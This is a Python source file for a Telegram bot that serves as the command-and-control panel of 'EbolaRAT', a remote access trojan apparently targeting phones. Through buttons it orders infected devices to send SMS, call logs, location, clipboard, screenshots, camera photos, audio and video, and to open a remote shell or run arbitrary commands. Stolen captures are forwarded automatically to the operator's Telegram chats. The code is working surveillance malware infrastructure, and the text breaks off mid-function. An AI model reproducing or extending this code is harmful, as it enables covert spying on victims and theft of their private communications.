#!/usr/bin/python
# -*- coding: utf-8 -*-
"""
[FIX] Telecommande Telegram d'EbolaRAT (bot + serveur multiclient).

Un seul processus :
  - bot Telegram (python-telegram-bot 21, long polling, aucun port entrant) ;
  - serveur TCP multiclient embarque via ServerControl (demarrable/arretable
    depuis Telegram sans tuer le bot) ;
  - toutes les commandes serveur/client accessibles par boutons inline ;
  - toutes les captures (images, screenshots, audios, videos) sont poussees
    automatiquement dans le(s) chat(s) admin, avec decoupage des fichiers
    volumineux pour respecter la limite Bot API (~50 Mo).

Configuration via variables d'environnement ou fichier .env (non commite) :
  TELEGRAM_BOT_TOKEN=123456:ABC...
  TELEGRAM_ADMIN_IDS=123456789,987654321
  TELEGRAM_NOTIFY_CHAT_IDS=...        (optionnel, ex: id du groupe)
  EBOLARAT_HOST=0.0.0.0
  EBOLARAT_PORT=3389
  EBOLARAT_TOKEN=...                  (optionnel, recommande)
  EBOLARAT_AUTOSTART=1                (demarre le serveur TCP avec le bot)
  TELEGRAM_MAX_UPLOAD_MB=45
  TELEGRAM_NOTIFY_SESSIONS=0          (1 = notifier connexions/deconnexions)
  TELEGRAM_STATE_FILE=bot_state.json
"""

import asyncio
import json
import logging
import os
import sys
from dataclasses import dataclass
from pathlib import Path

from telegram import InlineKeyboardButton, InlineKeyboardMarkup, InputFile, Update
from telegram.constants import ChatAction
from telegram.error import BadRequest, NetworkError, RetryAfter, TimedOut
from telegram.ext import (
    Application,
    ApplicationBuilder,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

from media_splitter import (
    DEFAULT_MAX_UPLOAD_BYTES,
    PHOTO_SAFE_BYTES,
    cleanup_plan,
    prepare_for_telegram,
    reassembly_hint,
)
from telegram_control import ServerControl

BASE_DIR = Path(__file__).resolve().parent
LOG = logging.getLogger("ebolarat_bot")

# --- commandes client (boutons sans argument) ------------------------------
CLIENT_COMMANDS = {
    "devinfo": "deviceInfo",
    "getip": "getIP",
    "getmac": "getMACAddress",
    "getsim": "getSimDetails",
    "getclip": "getClipData",
    "camlist": "camList",
    "loc": "getLocation",
    "sms_in": "getSMS inbox",
    "sms_sent": "getSMS sent",
    "calllogs": "getCallLogs",
    "screenshot": "screenshot",
    "startaudio": "startAudio",
    "stopaudio": "stopAudio",
    "stopvideo": "stopVideo",
    "shell": "shell",
    "shell_quit": "exit",
}


# ===========================================================================
# Configuration
# ===========================================================================
@dataclass
class BotConfig:
    token: str
    admin_ids: set
    notify_chat_ids: set
    host: str = "0.0.0.0"
    port: int = 3389
    auth_token: str = None
    autostart: bool = True
    max_upload_bytes: int = DEFAULT_MAX_UPLOAD_BYTES
    notify_sessions: bool = False
    state_file: Path = BASE_DIR / "bot_state.json"
    proxy_url: str = ""


def load_dotenv(path=".env"):
    """Charge un fichier .env simple (KEY=VALUE), sans ecraser l'environnement."""
    candidates = [Path(path), BASE_DIR / ".env"]
    seen = set()
    for candidate in candidates:
        try:
            candidate = candidate.resolve()
        except OSError:
            continue
        if candidate in seen or not candidate.is_file():
            continue
        seen.add(candidate)
        try:
            for raw in candidate.read_text(encoding="utf-8", errors="replace").splitlines():
                line = raw.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                key, value = line.split("=", 1)
                key = key.strip()
                value = value.strip().strip('"').strip("'")
                if key and key not in os.environ:
                    os.environ[key] = value
        except OSError:
            pass


def _parse_int_set(raw):
    result = set()
    for item in (raw or "").replace(";", ",").split(","):
        item = item.strip()
        if not item:
            continue
        try:
            value = int(item)
        except ValueError:
            raise ValueError(f"ID Telegram invalide: {item!r}")
        if value <= 0:
            raise ValueError(f"ID Telegram invalide: {value}")
        result.add(value)
    return result


def _env_bool(name, default=False):
    raw = os.environ.get(name)
    if raw is None:
        return default
    return raw.strip().lower() in ("1", "true", "yes", "on", "oui")


def load_config():
    load_dotenv()
    token = (os.environ.get("TELEGRAM_BOT_TOKEN") or "").strip()
    admin_ids = _parse_int_set(os.environ.get("TELEGRAM_ADMIN_IDS", ""))
    if not token:
        raise ValueError(
            "TELEGRAM_BOT_TOKEN manquant. Cree un bot avec @BotFather puis definis "
            "TELEGRAM_BOT_TOKEN dans l'environnement ou dans .env")
    if not admin_ids:
        raise ValueError(
            "TELEGRAM_ADMIN_IDS manquant. Mets ton (tes) ID(s) numerique(s) Telegram "
            "separes par des virgules (recupere-les via @userinfobot).")
    notify = _parse_int_set(os.environ.get("TELEGRAM_NOTIFY_CHAT_IDS", ""))
    try:
        port = int(os.environ.get("EBOLARAT_PORT", "3389"))
        if not (1 <= port <= 65535):
            raise ValueError
    except ValueError:
        raise ValueError("EBOLARAT_PORT invalide (1..65535)")
    try:
        max_mb = int(os.environ.get("TELEGRAM_MAX_UPLOAD_MB", "45"))
        if max_mb < 1:
            raise ValueError
    except ValueError:
        raise ValueError("TELEGRAM_MAX_UPLOAD_MB invalide")
    state_path = Path(os.environ.get("TELEGRAM_STATE_FILE", str(BASE_DIR / "bot_state.json")))
    return BotConfig(
        token=token,
        admin_ids=admin_ids,
        notify_chat_ids=notify,
        host=os.environ.get("EBOLARAT_HOST", "0.0.0.0") or "0.0.0.0",
        port=port,
        auth_token=(os.environ.get("EBOLARAT_TOKEN") or "").strip() or None,
        autostart=_env_bool("EBOLARAT_AUTOSTART", True),
        max_upload_bytes=max_mb * 1024 * 1024,
        notify_sessions=_env_bool("TELEGRAM_NOTIFY_SESSIONS", False),
        state_file=state_path,
        proxy_url=(os.environ.get("TELEGRAM_PROXY_URL")
                   or os.environ.get("HTTPS_PROXY")
                   or os.environ.get("https_proxy") or "").strip(),
    )


class BotState:
    """Petit etat persistant : chats autorises ayant deja parle au bot."""

    def __init__(self, path):
        self.path = Path(path)
        self.chats = set()
        self._load()

    def _load(self):
        try:
            if self.path.is_file():
                data = json.loads(self.path.read_text(encoding="utf-8"))
                for cid in data.get("chats", []):
                    try:
                        self.chats.add(int(cid))
                    except (TypeError, ValueError):
                        pass
        except Exception:
            LOG.warning("Etat bot illisible (%s), on repart a vide", self.path)

    def _save(self):
        try:
            self.path.parent.mkdir(parents=True, exist_ok=True)
            tmp = self.path.with_name(self.path.name + ".tmp")
            tmp.write_text(json.dumps({"chats": sorted(self.chats)}, indent=2),
                           encoding="utf-8")
            os.replace(tmp, self.path)
        except Exception as e:
            LOG.warning("Sauvegarde etat bot impossible: %s", e)

    def add_chat(self, chat_id):
        if chat_id is None:
            return
        try:
            chat_id = int(chat_id)
        except (TypeError, ValueError):
            return
        if chat_id not in self.chats:
            self.chats.add(chat_id)
            self._save()


# ===========================================================================
# Utilitaires d'affichage
# ===========================================================================
def format_size(num):
    try:
        num = float(num)
    except (TypeError, ValueError):
        return "?"
    for unit in ("o", "Ko", "Mo", "Go"):
        if num < 1024 or unit == "Go":
            if unit == "o":
                return f"{int(num)} {unit}"
            return f"{num:.1f} {unit}"
        num /= 1024.0
    return f"{num:.1f} Go"


def split_message(text, limit=3900):
    """Decoupe un texte long en morceaux <= limit (Telegram max 4096)."""
    text = "" if text is None else str(text)
    if len(text) <= limit:
        return [text] if text else [""]
    chunks = []
    remaining = text
    while len(remaining) > limit:
        cut = remaining.rfind("\n", 0, limit)
        if cut < limit // 2:
            cut = limit
        chunks.append(remaining[:cut])
        remaining = remaining[cut:].lstrip("\n")
    if remaining:
        chunks.append(remaining)
    return chunks


# ===========================================================================
# Bot
# ===========================================================================
class EbolaBot:
    def __init__(self, config):
        self.config = config
        self.control = ServerControl(
            host=config.host, port=config.port, auth_token=config.auth_token)
        self.state = BotState(config.state_file)
        self.loop = None
        self.queue = None
        self.app = None
        self.pending = {}            # (chat_id, user_id) -> (action, extra)
        self.shell_session_id = None
        self.control.add_listener(self._on_server_event)

    # --- evenements serveur -> queue asyncio --------------------------------
    def _on_server_event(self, event):
        loop = self.loop
        queue = self.queue
        if loop is None or queue is None or loop.is_closed():
            return
        try:
            loop.call_soon_threadsafe(queue.put_nowait, event)
        except RuntimeError:
            pass

    # --- autorisation -------------------------------------------------------
    def is_admin(self, update):
        user = update.effective_user
        return bool(user and user.id in self.config.admin_ids)

    def register_chat(self, update):
        chat = update.effective_chat
        if chat is not None and chat.id is not None:
            self.state.add_chat(chat.id)

    def target_chat_ids(self):
        # Si TELEGRAM_NOTIFY_CHAT_IDS est renseigne, il fait foi ; sinon on
        # notifie tous les chats autorises ou un admin a deja parle au bot.
        if self.config.notify_chat_ids:
            return sorted(self.config.notify_chat_ids)
        return sorted(self.state.chats)

    # --- envoi Telegram robuste --------------------------------------------
    async def _retry_call(self, factory, attempts=4):
        last_exc = None
        for attempt in range(attempts):
            try:
                return await factory()
            except RetryAfter as e:
                last_exc = e
                wait = float(getattr(e, "retry_after", 3) or 3) + 0.5
                LOG.warning("Telegram RetryAfter %.1fs", wait)
                await asyncio.sleep(wait)
            except (TimedOut, NetworkError) as e:
                last_exc = e
                if attempt + 1 < attempts:
                    LOG.warning("Telegram reseau (%s), nouvel essai %d/%d",
                                e.__class__.__name__, attempt + 2, attempts)
                    await asyncio.sleep(2.0 + attempt * 2.0)
            except BadRequest:
                raise
        if last_exc:
            raise last_exc
        return None

    async def safe_answer(self, query, text=None, show_alert=False):
        """Repond au callback sans jamais bloquer le traitement du bouton.

        Telegram peut etre lent/injoignable par intermittence : un timeout sur
        answer_callback_query ne doit pas empecher l'action demandee.
        """
        try:
            await query.answer(text=text, show_alert=show_alert,
                               connect_timeout=8, read_timeout=10)
        except Exception as e:
            LOG.warning("answer_callback_query ignore (%s)", e.__class__.__name__)

    async def send_text_to_targets(self, text):
        targets = self.target_chat_ids()
        if not targets:
            return
        chunks = split_message(text)
        app = self.app
        for chat_id in targets:
            for chunk in chunks:
                try:
                    await self._retry_call(lambda c=chunk, cid=chat_id:
                                           app.bot.send_message(
                                               chat_id=cid, text=c,
                                               disable_web_page_preview=True))
                except Exception as e:
                    LOG.warning("send_message chat=%s: %s", chat_id, e)

    async def answer(self, query, text, keyboard=None):
        try:
            await self._retry_call(
                lambda: query.edit_message_text(
                    text=text, reply_markup=keyboard,
                    disable_web_page_preview=True))
        except BadRequest as e:
            if "not modified" not in str(e).lower():
                LOG.debug("edit_message_text: %s", e)
        except Exception as e:
            LOG.warning("edit_message_text: %s", e)

    async def reply(self, message, text, keyboard=None):
        try:
            await self._retry_call(
                lambda: message.reply_text(
                    text=text, reply_markup=keyboard,
                    disable_web_page_preview=True))
        except Exception as e:
            LOG.warning("reply_text: %s", e)

    # --- menus --------------------------------------------------------------
    def kb_main(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("📱 Clients", callback_data="menu:sessions"),
             InlineKeyboardButton("⚙️ Commandes", callback_data="menu:cmds")],
            [InlineKeyboardButton("📡 Serveur", callback_data="menu:server"),
             InlineKeyboardButton("🔄 Statut", callback_data="menu:status")],
            [InlineKeyboardButton("📜 Logs actif", callback_data="menu:logs")],
        ])

    def kb_back(self, target="menu:main"):
        return InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Menu", callback_data=target)]])

    def kb_sessions(self):
        rows = []
        for s in self.control.sessions():
            label = s["label"] or s["model"] or (s["client_id"] or "?")[:8]
            mark = "✅" if s["is_active"] else ("🟢" if s["alive"] else "⚪")
            text = f"{mark} #{s['index']} {label} — {s['model']}"
            rows.append([InlineKeyboardButton(text, callback_data=f"use:{s['session_id'][:8]}")])
        rows.append([InlineKeyboardButton("🔄 Rafraîchir", callback_data="menu:sessions")])
        rows.append([InlineKeyboardButton("⬅️ Menu", callback_data="menu:main")])
        return InlineKeyboardMarkup(rows)

    def active_header(self):
        active = self.control.active_session()
        if active is None:
            return "Aucun client actif. Choisis-en un dans 📱 Clients."
        return f"Client actif : {self.control.describe(active)}"

    def kb_commands(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("ℹ️ Infos", callback_data="menu:info"),
             InlineKeyboardButton("📍 Localisation", callback_data="cmd:loc")],
            [InlineKeyboardButton("✉️ SMS", callback_data="menu:comms"),
             InlineKeyboardButton("📞 Appels", callback_data="cmd:calllogs"),
             InlineKeyboardButton("📋 Presse-papiers", callback_data="cmd:getclip")],
            [InlineKeyboardButton("🖼️ Screenshot", callback_data="cmd:screenshot"),
             InlineKeyboardButton("📸 Photo", callback_data="prompt:takepic"),
             InlineKeyboardButton("🎥 Vidéo", callback_data="menu:video")],
            [InlineKeyboardButton("🎤 Audio", callback_data="menu:audio"),
             InlineKeyboardButton("📳 Vibrate", callback_data="prompt:vibrate"),
             InlineKeyboardButton("🐚 Shell", callback_data="cmd:shell")],
            [InlineKeyboardButton("⚙️ Commande libre", callback_data="prompt:raw")],
            [InlineKeyboardButton("❌ Déconnecter ce client", callback_data="confirm:bye")],
            [InlineKeyboardButton("⬅️ Menu", callback_data="menu:main")],
        ])

    def kb_info(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("📱 deviceInfo", callback_data="cmd:devinfo"),
             InlineKeyboardButton("🌐 getIP", callback_data="cmd:getip")],
            [InlineKeyboardButton("🔗 getMAC", callback_data="cmd:getmac"),
             InlineKeyboardButton("📶 getSimDetails", callback_data="cmd:getsim")],
            [InlineKeyboardButton("📋 getClipData", callback_data="cmd:getclip"),
             InlineKeyboardButton("📷 camList", callback_data="cmd:camlist")],
            [InlineKeyboardButton("⬅️ Commandes", callback_data="menu:cmds")],
        ])

    def kb_comms(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("✉️ SMS reçus", callback_data="cmd:sms_in"),
             InlineKeyboardButton("📤 SMS envoyés", callback_data="cmd:sms_sent")],
            [InlineKeyboardButton("📞 Journal d'appels", callback_data="cmd:calllogs"),
             InlineKeyboardButton("📍 Position", callback_data="cmd:loc")],
            [InlineKeyboardButton("⬅️ Commandes", callback_data="menu:cmds")],
        ])

    def kb_audio(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("▶️ Démarrer audio", callback_data="cmd:startaudio"),
             InlineKeyboardButton("⏹️ Arrêter audio", callback_data="cmd:stopaudio")],
            [InlineKeyboardButton("⬅️ Commandes", callback_data="menu:cmds")],
        ])

    def kb_video(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("▶️ Démarrer vidéo", callback_data="prompt:startvideo"),
             InlineKeyboardButton("⏹️ Arrêter vidéo", callback_data="cmd:stopvideo")],
            [InlineKeyboardButton("⬅️ Commandes", callback_data="menu:cmds")],
        ])

    def kb_shell(self):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("⏹️ Quitter le shell", callback_data="cmd:shell_quit")],
        ])

    def kb_confirm(self, yes_data, no_data="menu:main"):
        return InlineKeyboardMarkup([
            [InlineKeyboardButton("✅ Oui", callback_data=yes_data),
             InlineKeyboardButton("❌ Non", callback_data=no_data)],
        ])

    def server_status_text(self):
        st = self.control.status()
        lines = []
        lines.append("📡 Serveur : " + ("🟢 Démarré" if st["running"] else "🔴 Arrêté"))
        lines.append(f"Écoute : {st['host']}:{st['port']}")
        lines.append(f"Clients connectés : {st['session_count']}")
        active = st.get("active")
        if active:
            label = active.get("label") or active.get("model") or (active.get("client_id") or "?")[:8]
            lines.append(f"Client actif : {label} ({active.get('client_id') or '?'})")
        else:
            lines.append("Client actif : aucun")
        if st.get("last_error"):
            lines.append(f"Dernière erreur : {st['last_error']}")
        return "\n".join(lines)

    def kb_server(self):
        running = self.control.running
        rows = []
        if running:
            rows.append([InlineKeyboardButton("⏹️ Arrêter le serveur", callback_data="confirm:srv_stop"),
                         InlineKeyboardButton("🔄 Redémarrer", callback_data="confirm:srv_restart")])
        else:
            rows.append([InlineKeyboardButton("▶️ Démarrer le serveur", callback_data="srv:start"),
                         InlineKeyboardButton("🔄 Statut", callback_data="menu:status")])
        rows.append([InlineKeyboardButton("📋 Sessions", callback_data="menu:sessions"),
                     InlineKeyboardButton("📢 Broadcast", callback_data="prompt:broadcast")])
        rows.append([InlineKeyboardButton("🏷️ Label actif", callback_data="prompt:label_active"),
                     InlineKeyboardButton("🏷️ Unlabel", callback_data="prompt:unlabel")])
        rows.append([InlineKeyboardButton("📜 Logs actif", callback_data="menu:logs"),
                     InlineKeyboardButton("❌ Bye client", callback_data="prompt:bye_ref")])
        rows.append([InlineKeyboardButton("⬅️ Menu", callback_data="menu:main")])
        return InlineKeyboardMarkup(rows)

    # --- handlers commandes ------------------------------------------------
    async def cmd_start(self, update, context):
        if not self.is_admin(update):
            return
        self.register_chat(update)
        await self.reply(update.message,
                         "Bienvenue dans la télécommande EbolaRAT.\n\n" + self.server_status_text(),
                         self.kb_main())

    async def cmd_status(self, update, context):
        if not self.is_admin(update):
            return
        self.register_chat(update)
        await self.reply(update.message, self.server_status_text(), self.kb_server())

    async def cmd_sessions(self, update, context):
        if not self.is_admin(update):
            return
        self.register_chat(update)
        await self.reply(update.message, self.sessions_text(), self.kb_sessions())

    async def cmd_help(self, update, context):
        if not self.is_admin(update):
            return
        self.register_chat(update)
        await self.reply(update.message,
                         "Commandes : /start /status /sessions /help\n"
                         "Utilise les boutons pour piloter le serveur et les clients. "
                         "Un texte libre est envoyé au client actif (ou au shell si actif).",
                         self.kb_main())

    async def cmd_unknown(self, update, context):
        if not self.is_admin(update):
            return
        self.register_chat(update)
        await self.reply(update.message, "Commande inconnue. Utilise /start ou les boutons.",
                         self.kb_main())

    def sessions_text(self):
        sessions = self.control.sessions()
        if not sessions:
            state = "Serveur arrêté." if not self.control.running else "Aucun client connecté."
            return f"📱 Clients\n{state}"
        lines = ["📱 Clients connectés :"]
        for s in sessions:
            label = s["label"] or "-"
            mark = "✅" if s["is_active"] else "▫️"
            lines.append(
                f"{mark} #{s['index']} {label} | {s['model']} | "
                f"{(s['client_id'] or '?')[:8]} | {s['state']}")
        lines.append("Sélectionne un client ci-dessous.")
        return "\n".join(lines)

    # --- texte libre / saisies en attente -----------------------------------
    async def on_text(self, update, context):
        if not self.is_admin(update):
            return
        self.register_chat(update)
        message = update.message
        if message is None or message.text is None:
            return
        text = message.text.strip()
        if not text:
            return
        key = (update.effective_chat.id, update.effective_user.id)
        pending = self.pending.pop(key, None)
        if pending:
            action, extra = pending
            await self.handle_pending(update, action, extra, text)
            return
        # mode shell : tout texte part au client actif
        if self.shell_session_id:
            active = self.control.active_session()
            if active and active.session_id == self.shell_session_id:
                ok, res = self.control.send(text)
                if not ok:
                    await self.reply(message, f"❌ {res}")
                    self.shell_session_id = None
                return
            self.shell_session_id = None
        # commande libre par defaut (comme le CLI)
        if not self.control.running:
            await self.reply(message, "Le serveur est arrêté. Utilise /start pour le démarrer.",
                             self.kb_main())
            return
        ok, res = self.control.send(text)
        if ok:
            await self.reply(message, f"📤 Envoyé à {self.control.describe(res)} : {text}",
                             self.kb_commands())
        else:
            await self.reply(message, f"❌ {res}", self.kb_commands())

    async def handle_pending(self, update, action, extra, text):
        message = update.message
        if action == "vibrate":
            try:
                n = int(text)
                if not (1 <= n <= 10):
                    raise ValueError
            except ValueError:
                await self.reply(message, "❌ Nombre attendu entre 1 et 10.", self.kb_commands())
                return
            await self.send_client_command(message, f"vibrate {n}")
        elif action in ("takepic", "startvideo"):
            try:
                cam = int(text)
                if cam < 0:
                    raise ValueError
            except ValueError:
                await self.reply(message, "❌ Identifiant caméra invalide (entier >= 0).",
                                 self.kb_commands())
                return
            cmd = f"takepic {cam}" if action == "takepic" else f"startVideo {cam}"
            await self.send_client_command(message, cmd)
        elif action == "raw":
            await self.send_client_command(message, text)
        elif action == "broadcast":
            sent, total, msg = self.control.broadcast(text)
            await self.reply(message, ("✅ " if sent else "⚠️ ") + msg, self.kb_server())
        elif action in ("label_active", "label_sid"):
            ref = None if action == "label_active" else extra
            if ref is None:
                active = self.control.active_session()
                if active is None:
                    await self.reply(message, "❌ Aucun client actif.", self.kb_server())
                    return
                ref = active.session_id
            ok, res = self.control.label(ref, text)
            if ok:
                await self.reply(message, f"✅ {res}", self.kb_server())
            else:
                await self.reply(message, f"❌ {res}", self.kb_server())
        elif action == "unlabel":
            ok, res = self.control.unlabel(text)
            if ok:
                await self.reply(message, f"✅ {res}", self.kb_server())
            else:
                await self.reply(message, f"❌ {res}", self.kb_server())
        elif action == "bye_ref":
            ok, res = self.control.disconnect(text)
            if ok:
                await self.reply(message, f"✅ {res}", self.kb_sessions())
            else:
                await self.reply(message, f"❌ {res}", self.kb_sessions())
        else:
            await self.reply(message, "Action inconnue.", self.kb_main())

    # --- envoi de commandes client -----------------------------------------
    async def send_client_command(self, message_or_query, command, from_callback=False):
        if self.shell_session_id and command not in ("exit", "shell"):
            text = "🐚 Mode shell actif : quitte d'abord le shell avant d'envoyer une autre commande."
            if from_callback:
                await self.answer(message_or_query, text, self.kb_shell())
            else:
                await self.reply(message_or_query, text, self.kb_shell())
            return False
        ok, res = self.control.send(command)
        if ok:
            desc = self.control.describe(res)
            text = f"📤 Envoyé à {desc} : {command}"
            if command == "shell":
                self.shell_session_id = res.session_id
                text += "\n🐚 Mode shell actif : écris tes commandes en texte libre."
                kb = self.kb_shell()
            elif command == "exit":
                self.shell_session_id = None
                kb = self.kb_commands()
            else:
                kb = self.kb_commands()
            if from_callback:
                await self.answer(message_or_query, text, kb)
            else:
                await self.reply(message_or_query, text, kb)
            return True
        text = f"❌ {res}"
        if from_callback:
            await self.answer(message_or_query, text, self.kb_commands())
        else:
            await self.reply(message_or_query, text, self.kb_commands())
        return False

    # --- callback boutons ---------------------------------------------------
    async def on_callback(self, update, context):
        query = update.callback_query
        if query is None:
            return
        if not self.is_admin(update):
            await self.safe_answer(query, "Non autorisé.", show_alert=False)
            return
        self.register_chat(update)
        data = query.data or ""
        await self.safe_answer(query)
        try:
            await self.handle_callback(query, data)
        except Exception:
            LOG.exception("Erreur callback %s", data)
            await self.answer(query, "❌ Erreur interne, voir la console du bot.", self.kb_main())

    async def handle_callback(self, query, data):
        # --- menus ---
        if data == "menu:main":
            self.shell_session_id = None
            await self.answer(query, self.server_status_text(), self.kb_main())
            return
        if data == "menu:status":
            await self.answer(query, self.server_status_text(), self.kb_server())
            return
        if data == "menu:sessions":
            await self.answer(query, self.sessions_text(), self.kb_sessions())
            return
        if data == "menu:cmds":
            text = "⚙️ Commandes\n" + self.active_header()
            if not self.control.running:
                text = "Le serveur est arrêté. Démarre-le depuis 📡 Serveur."
            await self.answer(query, text, self.kb_commands())
            return
        if data == "menu:info":
            await self.answer(query, "ℹ️ Infos\n" + self.active_header(), self.kb_info())
            return
        if data == "menu:comms":
            await self.answer(query, "✉️ Messages / appels\n" + self.active_header(), self.kb_comms())
            return
        if data == "menu:audio":
            await self.answer(query, "🎤 Audio\n" + self.active_header(), self.kb_audio())
            return
        if data == "menu:video":
            await self.answer(query, "🎥 Vidéo\n" + self.active_header(), self.kb_video())
            return
        if data == "menu:logs":
            ok, res = self.control.logs(None)
            text = res if ok else f"❌ {res}"
            await self.answer(query, "📜 Logs du client actif\n" + text[:3500], self.kb_main())
            return
        if data == "menu:server":
            await self.answer(query, self.server_status_text(), self.kb_server())
            return

        # --- sélection client ---
        if data.startswith("use:"):
            sid = data.split(":", 1)[1]
            ok, res = self.control.select(sid)
            if ok:
                self.shell_session_id = None
                await self.answer(query,
                                  f"✅ Client actif : {self.control.describe(res)}\n\n⚙️ Commandes",
                                  self.kb_commands())
            else:
                await self.answer(query, f"❌ {res}", self.kb_sessions())
            return

        # --- commandes sans argument ---
        if data.startswith("cmd:"):
            key = data.split(":", 1)[1]
            cmd = CLIENT_COMMANDS.get(key)
            if not cmd:
                await self.answer(query, "Commande inconnue.", self.kb_commands())
                return
            await self.send_client_command(query, cmd, from_callback=True)
            return

        # --- confirmations ---
        if data == "confirm:bye":
            active = self.control.active_session()
            if active is None:
                await self.answer(query, "Aucun client actif.", self.kb_commands())
                return
            await self.answer(query,
                              f"❌ Déconnecter {self.control.describe(active)} ?\n"
                              "(Le client se reconnectera automatiquement.)",
                              self.kb_confirm("confirm:bye_yes"))
            return
        if data == "confirm:bye_yes":
            active = self.control.active_session()
            if active is None:
                await self.answer(query, "Aucun client actif.", self.kb_commands())
                return
            ok, res = self.control.disconnect(active.session_id)
            self.shell_session_id = None
            await self.answer(query, ("✅ " if ok else "❌ ") + str(res), self.kb_sessions())
            return
        if data == "confirm:srv_stop":
            await self.answer(query, "⏹️ Arrêter le serveur TCP ?\nLes clients seront déconnectés.",
                              self.kb_confirm("confirm:srv_stop_yes", "menu:server"))
            return
        if data == "confirm:srv_stop_yes":
            ok, msg = await asyncio.to_thread(self.control.stop)
            self.shell_session_id = None
            await self.answer(query, self.server_status_text() + "\n\n" + ("✅ " if ok else "❌ ") + msg,
                              self.kb_server())
            return
        if data == "confirm:srv_restart":
            await self.answer(query, "🔄 Redémarrer le serveur TCP ?\nLes clients seront déconnectés.",
                              self.kb_confirm("confirm:srv_restart_yes", "menu:server"))
            return
        if data == "confirm:srv_restart_yes":
            ok, msg = await asyncio.to_thread(self.control.restart)
            self.shell_session_id = None
            await self.answer(query, self.server_status_text() + "\n\n" + ("✅ " if ok else "❌ ") + msg,
                              self.kb_server())
            return

        # --- serveur ---
        if data == "srv:start":
            ok, msg = await asyncio.to_thread(self.control.start)
            await self.answer(query, self.server_status_text() + "\n\n" + ("✅ " if ok else "❌ ") + msg,
                              self.kb_server())
            return

        # --- prompts de saisie ---
        if data.startswith("prompt:"):
            action = data.split(":", 1)[1]
            prompts = {
                "takepic": "📸 Envoie l'identifiant de la caméra (ex: 0 ou 1) :",
                "startvideo": "🎥 Envoie l'identifiant de la caméra (ex: 0 ou 1) :",
                "vibrate": "📳 Envoie un nombre de vibrations (1 à 10) :",
                "raw": "⚙️ Envoie la commande libre à exécuter sur le client actif :",
                "broadcast": "📢 Envoie la commande à diffuser à tous les clients actifs :",
                "label_active": "🏷️ Envoie le nom du label pour le client actif :",
                "unlabel": "🏷️ Envoie le nom du label à supprimer :",
                "bye_ref": "❌ Envoie la référence du client à déconnecter (#n, label, id) :",
            }
            extra = None
            if action not in prompts:
                await self.answer(query, "Action inconnue.", self.kb_main())
                return
            self.pending[(query.message.chat_id, query.from_user.id)] = (action, extra)
            await self.answer(query, prompts[action],
                              InlineKeyboardMarkup([[InlineKeyboardButton("Annuler", callback_data="cancel")]]))
            return
        if data == "cancel":
            self.pending.pop((query.message.chat_id, query.from_user.id), None)
            await self.answer(query, self.server_status_text(), self.kb_main())
            return
        if data == "noop":
            return
        await self.answer(query, "Action inconnue.", self.kb_main())

    # --- dispatcher d'evenements serveur -----------------------------------
    async def event_dispatcher(self, application):
        while True:
            event = await self.queue.get()
            try:
                await self.handle_event(event)
            except Exception:
                LOG.exception("Erreur traitement evenement %s", event.get("type") if isinstance(event, dict) else event)

    async def handle_event(self, event):
        if not isinstance(event, dict):
            return
        etype = event.get("type")
        if etype == "response":
            await self.handle_response_event(event)
        elif etype == "file_saved":
            await self.handle_file_event(event)
        elif etype == "session_authenticated":
            if self.config.notify_sessions:
                session = event.get("session")
                model = "-"
                if session is not None and isinstance(session.device_info, dict):
                    model = session.device_info.get("model", "-")
                await self.send_text_to_targets(
                    f"🟢 Client connecté : {self.control.describe(session)} ({model})")
        elif etype == "session_closed":
            session = event.get("session")
            if self.shell_session_id and session is not None \
                    and session.session_id == self.shell_session_id:
                self.shell_session_id = None
            if self.config.notify_sessions and session is not None and session.client_id:
                await self.send_text_to_targets(
                    f"🔴 Client déconnecté : {self.control.describe(session)}")

    async def handle_response_event(self, event):
        session = event.get("session")
        action = event.get("action", "")
        text = event.get("text", "")
        tag = self.control.describe(session)
        header = f"[{tag}] {action}"
        body = (header + ":\n" + text) if text else header
        await self.send_text_to_targets(body)

    async def handle_file_event(self, event):
        session = event.get("session")
        path = event.get("path")
        kind = event.get("kind", "File")
        size = event.get("size", 0)
        if not path or not os.path.isfile(path):
            return
        targets = self.target_chat_ids()
        if not targets:
            LOG.warning("Fichier recu mais aucun chat admin enregistre: %s", path)
            return
        tag = self.control.describe(session)
        try:
            plan = await asyncio.to_thread(
                prepare_for_telegram, path, self.config.max_upload_bytes, True)
        except Exception as e:
            LOG.exception("Preparation fichier %s impossible", path)
            await self.send_text_to_targets(f"[{tag}] ❌ Impossible de préparer {kind} ({e})")
            return
        try:
            parts = plan["parts"]
            total = plan["total_parts"]
            playable = plan["playable"]
            original_name = Path(plan["original"]).name
            base = f"[{tag}] {kind} — {format_size(size)} ({original_name})"
            hint = ""
            if plan["split"] and not playable:
                hint = reassembly_hint(parts, original_name)
            for idx, part in enumerate(parts, 1):
                caption = base
                if total > 1:
                    caption += f"\nPartie {idx}/{total}"
                    if playable:
                        caption += " (segment lisible)"
                    else:
                        caption += " — concatène les parties dans l'ordre"
                if hint:
                    caption += "\n" + hint
                if len(caption) > 1000:
                    caption = caption[:997] + "..."
                for chat_id in targets:
                    await self.send_file_to_chat(chat_id, part, kind, playable,
                                                 caption, split=plan["split"])
                if total > 1:
                    await asyncio.sleep(0.4)
        finally:
            cleanup_plan(plan)

    async def send_file_to_chat(self, chat_id, path, kind, playable, caption, split=False):
        bot = self.app.bot
        ext = Path(path).suffix.lower()
        kind_lower = (kind or "").lower()
        p = Path(path)
        try:
            await bot.send_chat_action(chat_id, ChatAction.UPLOAD_DOCUMENT)
        except Exception:
            pass

        async def _photo():
            with open(p, "rb") as fh:
                return await bot.send_photo(
                    chat_id=chat_id, photo=InputFile(fh, filename=p.name),
                    caption=caption)

        async def _video():
            with open(p, "rb") as fh:
                return await bot.send_video(
                    chat_id=chat_id, video=InputFile(fh, filename=p.name),
                    caption=caption, supports_streaming=True)

        async def _audio():
            with open(p, "rb") as fh:
                return await bot.send_audio(
                    chat_id=chat_id, audio=InputFile(fh, filename=p.name),
                    caption=caption)

        async def _document():
            with open(p, "rb") as fh:
                return await bot.send_document(
                    chat_id=chat_id, document=InputFile(fh, filename=p.name),
                    caption=caption)

        try:
